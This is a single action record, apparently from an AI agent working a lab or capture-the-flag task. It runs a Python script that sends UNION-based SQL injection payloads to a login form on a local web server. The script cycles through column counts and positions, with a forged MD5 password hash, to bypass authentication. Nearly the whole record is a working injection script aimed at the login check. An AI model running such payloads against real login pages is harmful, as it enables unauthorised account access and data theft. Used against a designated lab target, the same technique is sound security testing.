# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\npw='zzz'; m=hashlib.md5(pw.encode()).hexdigest()\n\ndef post(u,p):\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n\n# 系统测试列数 n 与 username/password 值位置（POST user=xxx, pw=zzz）\nfor n in range(1,9):\n    for ui in range(n):\n        for pi in range(n):\n            if ui==pi: continue\n            cols=[]\n            for k in range(n):\n                if k==ui: cols.append(\"'xxx'\")\n                elif k==pi: cols.append(\"'{}'\".format(m))\n                else: cols.append('NULL')\n            u=\"xxx' UNION SELECT {}-- -\".format(','.join(cols))\n            b=post(u,pw)\n            if 'Success' in b or (n\u003c=3):\n                print(n,ui,pi,b)\n    if 'Success' in b: break\nprint('done')\nEOF","timeout":120},"identifier":"systematic_union_positions"}
```

